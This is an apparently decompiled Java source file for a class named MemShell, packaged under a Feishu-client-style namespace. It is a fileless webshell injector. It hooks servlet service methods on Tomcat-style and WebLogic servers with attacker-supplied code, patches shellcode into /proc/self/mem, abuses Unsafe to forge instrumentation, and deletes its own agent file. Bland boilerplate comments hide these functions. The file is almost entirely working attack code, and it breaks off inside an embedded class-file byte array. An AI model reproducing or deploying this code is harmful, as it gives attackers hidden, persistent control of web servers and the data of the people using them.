package com.feishu.client.resource.tools;

import com.unboundid.util.StaticUtils;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.FileReader;
import java.io.IOException;
import java.io.InputStream;
import java.io.RandomAccessFile;
import java.lang.instrument.ClassDefinition;
import java.lang.instrument.Instrumentation;
import java.lang.management.ManagementFactory;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.net.URI;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.file.FileSystem;
import java.nio.file.FileSystems;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javafx.fxml.FXMLLoader;
import javassist.ClassClassPath;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtMethod;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;
import com.feishu.client.utils.ServerDetector;
import org.sqlite.util.OSInfo;
import sun.misc.Unsafe;

public class MemShell extends ClassLoader {
    public static String whatever;
    private Object Request;
    private Object Response;
    private Object Session;
    public static String action;
    public static String type;
    public static String className;
    public static String classBody;
    public static String libPath;
    public static String password;
    public static String antiAgent;
    public static String shellCode;
    public static String decryptClassStr;
    public static String decryptName;
    public static String path;
    private int pointerLength;
    private static final int SHT_DYNSYM = 11;
    private static final int STT_FUNC = 2;
    private static final int STT_GNU_IFUNC = 10;

    /**
     * 解析 parse 相关数据或状态。
     *
     * @param b b 参数
     * @return 处理后的结果数据
     */
    public Class parse(byte[] b) {
        return super.defineClass(b, 0, b.length);
    }

    public MemShell(ClassLoader c) {
        super(c);
        this.pointerLength = 8;
    }

    public MemShell() {
        this.pointerLength = 8;
    }

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, String> result = new HashMap<>();
        try {
            try {
                System.setProperty("jdk.attach.allowAttachSelf", "true");
                fillContext(obj);
                if (action.equals(AppConstants.GETTER_PREFIX)) {
                    String[] targetClassArr = {"/weblogic/servlet/internal/ServletStubImpl.class", "/jakarta/servlet/http/HttpServlet.class", "/javax/servlet/http/HttpServlet.class"};
                    int length = targetClassArr.length;
                    int i = 0;
                    while (true) {
                        if (i >= length) {
                            break;
                        }
                        String targetClass = targetClassArr[i];
                        InputStream input = getClass().getResourceAsStream(targetClass);
                        if (input == null) {
                            i++;
                        } else {
                            ByteArrayOutputStream bos = new ByteArrayOutputStream();
                            byte[] buf = new byte[1024];
                            for (int length2 = input.read(buf); length2 > 0; length2 = input.read(buf)) {
                                bos.write(buf, 0, length2);
                            }
                            Map<String, String> classObj = new HashMap<>();
                            classObj.put("className", targetClass);
                            classObj.put("classBody", base64encode(bos.toByteArray()));
                            result.put("status", "success");
                            result.put("msg", buildJson(classObj, false));
                        }
                    }
                } else if (action.equals("injectAgentNoFile")) {
                    enableAttachSelf();
                    doInjectAgentNoFile(className, base64decode(classBody), Boolean.parseBoolean(antiAgent));
                    result.put("status", "success");
                    result.put("msg", "");
                } else if (action.equals("injectAgent")) {
                    doInjectAgent(Boolean.parseBoolean(antiAgent));
                    result.put("status", "success");
                    result.put("msg", "MemShell Agent Injected Successfully.");
                } else if (type.equals("injectFilter")) {
                    result.put("status", "success");
                    result.put("msg", "MemShell Agent Injected Successfully.");
                } else if (!type.equals("Filter") && type.equals("Servlet")) {
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    return true;
                } catch (Exception e) {
                    return true;
                }
            } catch (Throwable e2) {
                result.put("status", "fail");
                result.put("msg", e2.getMessage());
                e2.printStackTrace();
                try {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    write2.invoke(so2, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                    return true;
                } catch (Exception e3) {
                    return true;
                }
            }
        } catch (Throwable th) {
            try {
                Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write3 = so3.getClass().getMethod("write", byte[].class);
                write3.invoke(so3, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
            } catch (Exception e4) {
            }
            throw th;
        }
    }

    /**
     * 处理 agentmain 业务逻辑。
     *
     * @param args args 参数
     * @param inst inst 参数
     */
    public static void agentmain(String args, Instrumentation inst) {
        Class<?>[] cLasses = inst.getAllLoadedClasses();
        byte[] bArr = new byte[0];
        Map<String, Map<String, Object>> targetClasses = new HashMap<>();
        Map<String, Object> targetClassJavaxMap = new HashMap<>();
        targetClassJavaxMap.put("methodName", AppConstants.FIELD_SERVICE);
        List<String> paramJavaxClsStrList = new ArrayList<>();
        paramJavaxClsStrList.add("javax.servlet.ServletRequest");
        paramJavaxClsStrList.add("javax.servlet.ServletResponse");
        targetClassJavaxMap.put("paramList", paramJavaxClsStrList);
        targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        Map<String, Object> targetClassJakartaMap = new HashMap<>();
        targetClassJakartaMap.put("methodName", AppConstants.FIELD_SERVICE);
        List<String> paramJakartaClsStrList = new ArrayList<>();
        paramJakartaClsStrList.add("jakarta.servlet.ServletRequest");
        paramJakartaClsStrList.add("jakarta.servlet.ServletResponse");
        targetClassJakartaMap.put("paramList", paramJakartaClsStrList);
        targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        targetClasses.put("jakarta.servlet.http.HttpServlet", targetClassJakartaMap);
        ClassPool cPool = ClassPool.getDefault();
        if (ServerDetector.isWebLogic()) {
            targetClasses.clear();
            Map<String, Object> targetClassWeblogicMap = new HashMap<>();
            targetClassWeblogicMap.put("methodName", "execute");
            List<String> paramWeblogicClsStrList = new ArrayList<>();
            paramWeblogicClsStrList.add("javax.servlet.ServletRequest");
            paramWeblogicClsStrList.add("javax.servlet.ServletResponse");
            targetClassWeblogicMap.put("paramList", paramWeblogicClsStrList);
            targetClasses.put("weblogic.servlet.internal.ServletStubImpl", targetClassWeblogicMap);
        }
        for (Class<?> cls : cLasses) {
            if (targetClasses.keySet().contains(cls.getName())) {
                String targetClassName = cls.getName();
                try {
                    shellCode = String.format(shellCode, path, decryptClassStr, decryptName);
                    if (targetClassName.equals("jakarta.servlet.http.HttpServlet")) {
                        shellCode = shellCode.replace("javax.servlet", "jakarta.servlet");
                    }
                    ClassClassPath classPath = new ClassClassPath(cls);
                    cPool.insertClassPath(classPath);
                    cPool.importPackage("java.lang.reflect.Method");
                    cPool.importPackage("javax.crypto.Cipher");
                    List<CtClass> paramClsList = new ArrayList<>();
                    for (Object parameterClassName : (List<?>) targetClasses.get(targetClassName).get("paramList")) {
                        paramClsList.add(cPool.get(parameterClassName.toString()));
                    }
                    CtClass cClass = cPool.get(targetClassName);
                    String methodName = targetClasses.get(targetClassName).get("methodName").toString();
                    CtMethod cMethod = cClass.getDeclaredMethod(methodName, (CtClass[]) paramClsList.toArray(new CtClass[paramClsList.size()]));
                    cMethod.insertBefore(shellCode);
                    cClass.detach();
                    byte[] data = cClass.toBytecode();
                    inst.redefineClasses(new ClassDefinition[]{new ClassDefinition(cls, data)});
                } catch (Error error) {
                    error.printStackTrace();
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        }
    }

    /**
     * 处理 modifyJar 业务逻辑。
     *
     * @param pathToJAR pathToJAR 参数
     * @param pathToClassInsideJAR pathToClassInsideJAR 参数
     * @param classBytes classBytes 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static void modifyJar(String pathToJAR, String pathToClassInsideJAR, byte[] classBytes) throws Exception {
        String classFileName = pathToClassInsideJAR.replace(FXMLLoader.ESCAPE_PREFIX, "/").substring(0, pathToClassInsideJAR.lastIndexOf(47));
        FileOutputStream fos = new FileOutputStream(classFileName);
        fos.write(classBytes);
        fos.flush();
        fos.close();
        Map<String, String> launchenv = new HashMap<>();
        URI launchuri = URI.create("jar:" + new File(pathToJAR).toURI());
        launchenv.put(AppConstants.ACTION_CREATE, "true");
        FileSystem zipfs = FileSystems.newFileSystem(launchuri, launchenv);
        try {
            Path externalClassFile = Paths.get(classFileName, new String[0]);
            Path pathInJarfile = zipfs.getPath(pathToClassInsideJAR, new String[0]);
            Files.copy(externalClassFile, pathInJarfile, StandardCopyOption.REPLACE_EXISTING);
            if (zipfs != null) {
                zipfs.close();
            }
        } catch (Throwable th) {
            if (zipfs != null) {
                try {
                    zipfs.close();
                } catch (Throwable th2) {
                    th.addSuppressed(th2);
                }
            }
            throw th;
        }
    }

    /**
     * 处理 doInjectAgent 业务逻辑。
     *
     * @param antiAgent2 antiAgent2 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public void doInjectAgent(boolean antiAgent2) throws Exception {
        try {
            try {
                try {
                    enableAttachSelf();
                    Class<?> clsLoadClass = ClassLoader.getSystemClassLoader().loadClass("com.sun.tools.attach.VirtualMachine");
                    Method attachMethod = clsLoadClass.getDeclaredMethod("attach", String.class);
                    Method loadAgentMethod = clsLoadClass.getDeclaredMethod("loadAgent", String.class, String.class);
                    Object obj = attachMethod.invoke(clsLoadClass, getCurrentPID());
                    loadAgentMethod.invoke(obj, libPath, base64encode(path) + "|" + password + "|Decrypt");
                    if (antiAgent2) {
                        antiAgentLinux();
                    }
                    new File(libPath).delete();
                } catch (Exception e) {
                    e.printStackTrace();
                    new File(libPath).delete();
                }
            } catch (Error error) {
                error.printStackTrace();
                new File(libPath).delete();
            }
        } catch (Throwable th) {
            new File(libPath).delete();
            throw th;
        }
    }

    /**
     * 处理 agentForLinux 业务逻辑。
     *
     * @param className2 className2 参数
     * @param classBody2 classBody2 参数
     * @param antiAgent2 antiAgent2 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void agentForLinux(String className2, byte[] classBody2, boolean antiAgent2) throws Exception {
        FileReader fin = new FileReader("/proc/self/maps");
        BufferedReader reader = new BufferedReader(fin);
        long RandomAccessFile_length = 0;
        long JNI_GetCreatedJavaVMs = 0;
        while (true) {
            String line = reader.readLine();
            if (line == null) {
                break;
            }
            String[] splits = line.trim().split(" ");
            if (line.endsWith("libjava.so") && RandomAccessFile_length == 0) {
                String[] addr_range = splits[0].split(AppConstants.HYPHEN);
                long libbase = Long.parseLong(addr_range[0], 16);
                String elfpath = splits[splits.length - 1];
                RandomAccessFile_length = find_symbol(elfpath, "Java_java_io_RandomAccessFile_length", libbase);
            } else if (line.endsWith("libjvm.so") && JNI_GetCreatedJavaVMs == 0) {
                String[] addr_range2 = splits[0].split(AppConstants.HYPHEN);
                long libbase2 = Long.parseLong(addr_range2[0], 16);
                String elfpath2 = splits[splits.length - 1];
                JNI_GetCreatedJavaVMs = find_symbol(elfpath2, "JNI_GetCreatedJavaVMs", libbase2);
            }
            if (JNI_GetCreatedJavaVMs != 0 && RandomAccessFile_length != 0) {
                break;
            }
        }
        fin.close();
        System.out.printf("Java_java_io_RandomAccessFile_length 0x%x\n", Long.valueOf(RandomAccessFile_length));
        System.out.printf("JNI_GetCreatedJavaVMs 0x%x\n", Long.valueOf(JNI_GetCreatedJavaVMs));
        RandomAccessFile fout = new RandomAccessFile("/proc/self/mem", "rw");
        byte[] stack_align = {85, 72, -119, -27, 72, -57, -64, 15, 0, 0, 0, 72, -9, -48};
        byte[] movabs_rax = {72, -72};
        ByteBuffer buffer = ByteBuffer.allocate(8);
        buffer.order(ByteOrder.LITTLE_ENDIAN);
        buffer.putLong(0, JNI_GetCreatedJavaVMs);
        byte[] b = {72, -125, -20, 64, 72, 49, -10, 72, -1, -58, 72, -115, 84, 36, 4, 72, -115, 124, 36, 8, -1, -48, 72, -117, 124, 36, 8, 72, -115, 116, 36, 16, -70, 0, 2, 1, 48, 72, -117, 7, -1, 80, 48, 72, -117, 68, 36, 16, 72, -125, -60, 64, -55, -61};
        int shellcode_len = b.length + 8 + movabs_rax.length + stack_align.length;
        long landingpad = RandomAccessFile_length;
        byte[] backup = new byte[shellcode_len];
        fout.seek(landingpad);
        fout.read(backup);
        fout.seek(landingpad);
        fout.write(stack_align);
        fout.write(movabs_rax);
        fout.write(buffer.array());
        fout.write(b);
        fout.close();
        long native_jvmtienv = fout.length();
        System.out.printf("native_jvmtienv %x\n", Long.valueOf(native_jvmtienv));
        RandomAccessFile fout2 = new RandomAccessFile("/proc/self/mem", "rw");
        fout2.seek(RandomAccessFile_length);
        fout2.write(backup);
        fout2.close();
        try {
            Field field = Unsafe.class.getDeclaredField("theUnsafe");
            field.setAccessible(true);
            Unsafe unsafe = (Unsafe) field.get(null);
            unsafe.putByte(native_jvmtienv + 361, (byte) 2);
            long JPLISAgent = unsafe.allocateMemory(4096L);
            unsafe.putLong(JPLISAgent + 8, native_jvmtienv);
            try {
                Class<?> instrument_clazz = Class.forName("sun.instrument.InstrumentationImpl");
                Constructor<?> constructor = instrument_clazz.getDeclaredConstructor(Long.TYPE, Boolean.TYPE, Boolean.TYPE);
                constructor.setAccessible(true);
                Object inst = constructor.newInstance(Long.valueOf(JPLISAgent), true, false);
                ClassDefinition definition = new ClassDefinition(Class.forName(className2), classBody2);
                Method redefineClazz = instrument_clazz.getMethod("redefineClasses", ClassDefinition[].class);
                redefineClazz.invoke(inst, new ClassDefinition[]{definition});
            } catch (Exception e) {
                e.printStackTrace();
            }
            fout2.getFD();
            if (antiAgent2) {
                antiAgentLinux();
            }
        } catch (Exception e2) {
            throw new AssertionError(e2);
        }
    }

    /**
     * 处理 agentForWindow 业务逻辑。
     *
     * @param className2 className2 参数
     * @param classBody2 classBody2 参数
     * @param antiAgent2 antiAgent2 参数
     * @throws Throwable 调用过程中发生业务处理异常时抛出
     */
    private void agentForWindow(String className2, byte[] classBody2, boolean antiAgent2) throws Throwable {
        byte[] inject = {-54, -2, -70, -66, 0, 0, 0, 50, 0, -57, 7, 0, 2, 1, 0, 38, 115, 117, 110, 47, 116, 111, 111, 108, 115, 47, 97, 116, 116, 97, 99, 104, 47, 87, 105, 110, 100, 111, 119, 115, 86, 105, 114, 116, 117, 97, 108, 77, 97, 99, 104, 105, 110, 101, 7, 0, 4, 1, 0, 16, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 1, 0, 13, 112, 111, 105, 110, 116, 101, 114, 76, 101, 110, 103, 116, 104, 1, 0, 1, 73, 1, 0, 9, 99, 108, 97, 115, 115, 78, 97, 109, 101, 1, 0, 18, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 116, 114, 105, 110, 103, 59, 1, 0, 9, 99, 108, 97, 115, 115, 66, 111, 100, 121, 1, 0, 2, 91, 66, 1, 0, 8, 60, 99, 108, 105, 110, 105, 116, 62, 1, 0, 3, 40, 41, 86, 1, 0, 4, 67, 111, 100, 101, 9, 0, 1, 0, 15, 12, 0, 5, 0, 6, 1, 0, 15, 76, 105, 110, 101, 78, 117, 109, 98, 101, 114, 84, 97, 98, 108, 101, 1, 0, 18, 76, 111, 99, 97, 108, 86, 97, 114, 105, 97, 98, 108, 101, 84, 97, 98, 108, 101, 1, 0, 6, 60, 105, 110, 105, 116, 62, 10, 0, 3, 0, 20, 12, 0, 18, 0, 12, 1, 0, 4, 116, 104, 105, 115, 1, 0, 40, 76, 115, 117, 110, 47, 116, 111, 111, 108, 115, 47, 97, 116, 116, 97, 99, 104, 47, 87, 105, 110, 100, 111, 119, 115, 86, 105, 114, 116, 117, 97, 108, 77, 97, 99, 104, 105, 110, 101, 59, 1, 0, 7, 101, 110, 113, 117, 101, 117, 101, 1, 0, 61, 40, 74, 91, 66, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 116, 114, 105, 110, 103, 59, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 116, 114, 105, 110, 103, 59, 91, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 41, 86, 1, 0, 10, 69, 120, 99, 101, 112, 116, 105, 111, 110, 115, 7, 0, 27, 1, 0, 19, 106, 97, 118, 97, 47, 105, 111, 47, 73, 79, 69, 120, 99, 101, 112, 116, 105, 111, 110, 1, 0, 4, 119, 111, 114, 107, 7, 0, 30, 1, 0, 19, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 69, 120, 99, 101, 112, 116, 105, 111, 110, 7, 0, 32, 1, 0, 15, 115, 117, 110, 47, 109, 105, 115, 99, 47, 85, 110, 115, 97, 102, 101, 8, 0, 34, 1, 0, 9, 116, 104, 101, 85, 110, 115, 97, 102, 101, 10, 0, 36, 0, 38, 7, 0, 37, 1, 0, 15, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 67, 108, 97, 115, 115, 12, 0, 39, 0, 40, 1, 0, 16, 103, 101, 116, 68, 101, 99, 108, 97, 114, 101, 100, 70, 105, 101, 108, 100, 1, 0, 45, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 116, 114, 105, 110, 103, 59, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 70, 105, 101, 108, 100, 59, 10, 0, 42, 0, 44, 7, 0, 43, 1, 0, 23, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 70, 105, 101, 108, 100, 12, 0, 45, 0, 46, 1, 0, 13, 115, 101, 116, 65, 99, 99, 101, 115, 115, 105, 98, 108, 101, 1, 0, 4, 40, 90, 41, 86, 10, 0, 42, 0, 48, 12, 0, 49, 0, 50, 1, 0, 3, 103, 101, 116, 1, 0, 38, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 7, 0, 52, 1, 0, 24, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 65, 115, 115, 101, 114, 116, 105, 111, 110, 69, 114, 114, 111, 114, 10, 0, 51, 0, 54, 12, 0, 18, 0, 55, 1, 0, 21, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 41, 86, 5, 0, 0, 0, 0, 0, 0, 16, 0, 10, 0, 31, 0, 59, 12, 0, 60, 0, 61, 1, 0, 14, 97, 108, 108, 111, 99, 97, 116, 101, 77, 101, 109, 111, 114, 121, 1, 0, 4, 40, 74, 41, 74, 10, 0, 1, 0, 63, 12, 0, 64, 0, 65, 1, 0, 28, 108, 111, 110, 103, 50, 66, 121, 116, 101, 65, 114, 114, 97, 121, 95, 76, 105, 116, 116, 108, 101, 95, 69, 110, 100, 105, 97, 110, 1, 0, 6, 40, 74, 73, 41, 91, 66, 10, 0, 1, 0, 67, 12, 0, 68, 0, 69, 1, 0, 12, 114, 101, 112, 108, 97, 99, 101, 66, 121, 116, 101, 115, 1, 0, 10, 40, 91, 66, 91, 66, 91, 66, 41, 91, 66, 9, 0, 1, 0, 71, 12, 0, 9, 0, 10, 8, 0, 73, 1, 0, 6, 97, 116, 116, 97, 99, 104, 10, 0, 75, 0, 77, 7, 0, 76, 1, 0, 16, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 121, 115, 116, 101, 109, 12, 0, 78, 0, 79, 1, 0, 11, 108, 111, 97, 100, 76, 105, 98, 114, 97, 114, 121, 1, 0, 21, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 116, 114, 105, 110, 103, 59, 41, 86, 5, -1, -1, -1, -1, -1, -1, -1, -1, 8, 0, 23, 10, 0, 1, 0, 84, 12, 0, 23, 0, 24, 10, 0, 29, 0, 86, 12, 
        0, 87, 0, 12, 1, 0, 15, 112, 114, 105, 110, 116, 83, 116, 97, 99, 107, 84, 114, 97, 99, 101, 10, 0, 31, 0, 89, 12, 0, 90, 0, 61, 1, 0, 7, 103, 101, 116, 76, 111, 110, 103, 5, 0, 0, 0, 0, 0, 0, 0, -55, 10, 0, 31, 0, 94, 12, 0, 95, 0, 96, 1, 0, 7, 112, 117, 116, 66, 121, 116, 101, 1, 0, 5, 40, 74, 66, 41, 86, 5, 0, 0, 0, 0, 0, 0, 1, 105, 8, 0, 100, 1, 0, 34, 115, 117, 110, 46, 105, 110, 115, 116, 114, 117, 109, 101, 110, 116, 46, 73, 110, 115, 116, 114, 117, 109, 101, 110, 116, 97, 116, 105, 111, 110, 73, 109, 112, 108, 10, 0, 36, 0, 102, 12, 0, 103, 0, 104, 1, 0, 7, 102, 111, 114, 78, 97, 109, 101, 1, 0, 37, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 116, 114, 105, 110, 103, 59, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 67, 108, 97, 115, 115, 59, 9, 0, 106, 0, 108, 7, 0, 107, 1, 0, 14, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 76, 111, 110, 103, 12, 0, 109, 0, 110, 1, 0, 4, 84, 89, 80, 69, 1, 0, 17, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 67, 108, 97, 115, 115, 59, 9, 0, 112, 0, 108, 7, 0, 113, 1, 0, 17, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 66, 111, 111, 108, 101, 97, 110, 10, 0, 36, 0, 115, 12, 0, 116, 0, 117, 1, 0, 22, 103, 101, 116, 68, 101, 99, 108, 97, 114, 101, 100, 67, 111, 110, 115, 116, 114, 117, 99, 116, 111, 114, 1, 0, 51, 40, 91, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 67, 108, 97, 115, 115, 59, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 67, 111, 110, 115, 116, 114, 117, 99, 116, 111, 114, 59, 10, 0, 119, 0, 44, 7, 0, 120, 1, 0, 29, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 67, 111, 110, 115, 116, 114, 117, 99, 116, 111, 114, 10, 0, 106, 0, 122, 12, 0, 123, 0, 124, 1, 0, 7, 118, 97, 108, 117, 101, 79, 102, 1, 0, 19, 40, 74, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 76, 111, 110, 103, 59, 10, 0, 112, 0, 126, 12, 0, 123, 0, 127, 1, 0, 22, 40, 90, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 66, 111, 111, 108, 101, 97, 110, 59, 10, 0, 119, 0, -127, 12, 0, -126, 0, -125, 1, 0, 11, 110, 101, 119, 73, 110, 115, 116, 97, 110, 99, 101, 1, 0, 39, 40, 91, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 7, 0, -123, 1, 0, 36, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 105, 110, 115, 116, 114, 117, 109, 101, 110, 116, 47, 67, 108, 97, 115, 115, 68, 101, 102, 105, 110, 105, 116, 105, 111, 110, 9, 0, 1, 0, -121, 12, 0, 7, 0, 8, 10, 0, -124, 0, -119, 12, 0, 18, 0, -118, 1, 0, 22, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 67, 108, 97, 115, 115, 59, 91, 66, 41, 86, 8, 0, -116, 1, 0, 15, 114, 101, 100, 101, 102, 105, 110, 101, 67, 108, 97, 115, 115, 101, 115, 7, 0, -114, 1, 0, 39, 91, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 105, 110, 115, 116, 114, 117, 109, 101, 110, 116, 47, 67, 108, 97, 115, 115, 68, 101, 102, 105, 110, 105, 116, 105, 111, 110, 59, 10, 0, 36, 0, -112, 12, 0, -111, 0, -110, 1, 0, 9, 103, 101, 116, 77, 101, 116, 104, 111, 100, 1, 0, 64, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 83, 116, 114, 105, 110, 103, 59, 91, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 67, 108, 97, 115, 115, 59, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 77, 101, 116, 104, 111, 100, 59, 10, 0, -108, 0, -106, 7, 0, -107, 1, 0, 24, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 77, 101, 116, 104, 111, 100, 12, 0, -105, 0, -104, 1, 0, 6, 105, 110, 118, 111, 107, 101, 1, 0, 57, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 91, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 41, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 10, 0, -102, 0, 86, 7, 0, -101, 1, 0, 19, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 84, 104, 114, 111, 119, 97, 98, 108, 101, 1, 0, 6, 117, 110, 115, 97, 102, 101, 1, 0, 17, 76, 115, 117, 110, 47, 109, 105, 115, 99, 47, 85, 110, 115, 97, 102, 101, 59, 1, 0, 5, 102, 105, 101, 108, 100, 1, 0, 25, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 70, 105, 101, 108, 100, 59, 1, 0, 1, 101, 1, 0, 21, 76, 106, 
        97, 118, 97, 47, 108, 97, 110, 103, 47, 69, 120, 99, 101, 112, 116, 105, 111, 110, 59, 1, 0, 10, 74, 80, 76, 73, 83, 65, 103, 101, 110, 116, 1, 0, 1, 74, 1, 0, 3, 98, 117, 102, 1, 0, 4, 115, 116, 117, 98, 1, 0, 15, 110, 97, 116, 105, 118, 101, 95, 106, 118, 109, 116, 105, 101, 110, 118, 1, 0, 16, 105, 110, 115, 116, 114, 117, 109, 101, 110, 116, 95, 99, 108, 97, 122, 122, 1, 0, 11, 99, 111, 110, 115, 116, 114, 117, 99, 116, 111, 114, 1, 0, 31, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 67, 111, 110, 115, 116, 114, 117, 99, 116, 111, 114, 59, 1, 0, 4, 105, 110, 115, 116, 1, 0, 18, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 1, 0, 10, 100, 101, 102, 105, 110, 105, 116, 105, 111, 110, 1, 0, 38, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 105, 110, 115, 116, 114, 117, 109, 101, 110, 116, 47, 67, 108, 97, 115, 115, 68, 101, 102, 105, 110, 105, 116, 105, 111, 110, 59, 1, 0, 13, 114, 101, 100, 101, 102, 105, 110, 101, 67, 108, 97, 122, 122, 1, 0, 26, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 77, 101, 116, 104, 111, 100, 59, 1, 0, 5, 101, 114, 114, 111, 114, 1, 0, 21, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 84, 104, 114, 111, 119, 97, 98, 108, 101, 59, 1, 0, 22, 76, 111, 99, 97, 108, 86, 97, 114, 105, 97, 98, 108, 101, 84, 121, 112, 101, 84, 97, 98, 108, 101, 1, 0, 20, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 67, 108, 97, 115, 115, 60, 42, 62, 59, 1, 0, 34, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 114, 101, 102, 108, 101, 99, 116, 47, 67, 111, 110, 115, 116, 114, 117, 99, 116, 111, 114, 60, 42, 62, 59, 1, 0, 13, 83, 116, 97, 99, 107, 77, 97, 112, 84, 97, 98, 108, 101, 7, 0, 10, 1, 0, 1, 108, 1, 0, 6, 108, 101, 110, 103, 116, 104, 1, 0, 5, 97, 114, 114, 97, 121, 1, 0, 1, 105, 10, 0, 75, 0, -68, 12, 0, -67, 0, -66, 1, 0, 9, 97, 114, 114, 97, 121, 99, 111, 112, 121, 1, 0, 42, 40, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 73, 76, 106, 97, 118, 97, 47, 108, 97, 110, 103, 47, 79, 98, 106, 101, 99, 116, 59, 73, 73, 41, 86, 1, 0, 5, 98, 121, 116, 101, 115, 1, 0, 10, 98, 121, 116, 101, 83, 111, 117, 114, 99, 101, 1, 0, 10, 98, 121, 116, 101, 84, 97, 114, 103, 101, 116, 1, 0, 2, 98, 108, 1, 0, 1, 90, 1, 0, 1, 